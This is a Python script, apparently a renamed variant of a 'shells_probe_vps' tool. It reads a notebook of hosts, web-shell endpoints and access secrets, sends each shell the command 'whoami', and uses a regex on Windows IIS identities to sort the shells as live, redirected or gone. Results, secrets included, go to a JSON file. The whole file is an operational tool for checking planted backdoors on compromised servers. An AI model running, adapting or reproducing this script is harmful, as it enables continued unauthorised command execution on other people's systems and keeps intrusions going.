#!/usr/bin/env python3
"""Variant of shells_probe_vps with renamed status tokens and query field names."""

import json
import re
import urllib.request
import urllib.parse

SOURCE_NOTEBOOK = "access_notes.txt"
OUTPUT_JSON = "probe_out.json"

WINDOWS_ID = re.compile(
    r"(?i)(IIS APPPOOL\\[^\s]+|NT AUTHORITY\\[^\s]+)\s+isSystem=(True|False)"
)
MOVED_TITLE = "Object moved"

STATE_OK = "LIVE"
STATE_REDIRECT = "LIVE-REDIR"
STATE_GONE = "GONE-404"
STATE_BLANK = "GONE-EMPTY"


def load_targets(path):
    for line in open(path, encoding="utf-8"):
        if "|" not in line:
            continue
        host, endpoint, secret, *_ = [p.strip() for p in line.split("|")]
        if host.startswith("#"):
            continue
        yield host, endpoint, secret


def decide(http_code, payload):
    body = payload.decode("utf-8", "replace")
    clip = body[:70]
    if MOVED_TITLE in body:
        return STATE_REDIRECT, clip
    hit = WINDOWS_ID.search(body)
    if hit:
        return STATE_OK, hit.group(0)[:70]
    if not body.strip():
        return STATE_BLANK, clip
    if str(http_code) == "404":
        return STATE_GONE, clip
    return STATE_BLANK, clip


def fetch(host, endpoint, secret):
    qs = urllib.parse.urlencode({"key": secret, "exec": "whoami"})
    url = endpoint + ("&" if "?" in endpoint else "?") + qs
    req = urllib.request.Request(url, headers={"User-Agent": "iis-check/2"})
    with urllib.request.urlopen(req, timeout=20) as resp:
        body = resp.read()
        state, snippet = decide(resp.status, body)
        return {
            "status": state,
            "code": str(resp.status),
            "host": host,
            "url": endpoint,
            "secret": secret,
            "snippet": snippet,
        }


def main():
    rows = []
    for host, endpoint, secret in load_targets(SOURCE_NOTEBOOK):
        try:
            rows.append(fetch(host, endpoint, secret))
        except OSError:
            rows.append(
                {
                    "status": STATE_BLANK,
                    "code": "000",
                    "host": host,
                    "url": endpoint,
                    "secret": secret,
                    "snippet": "",
                }
            )
    with open(OUTPUT_JSON, "w", encoding="utf-8") as out:
        json.dump(rows, out, indent=2)


if __name__ == "__main__":
    main()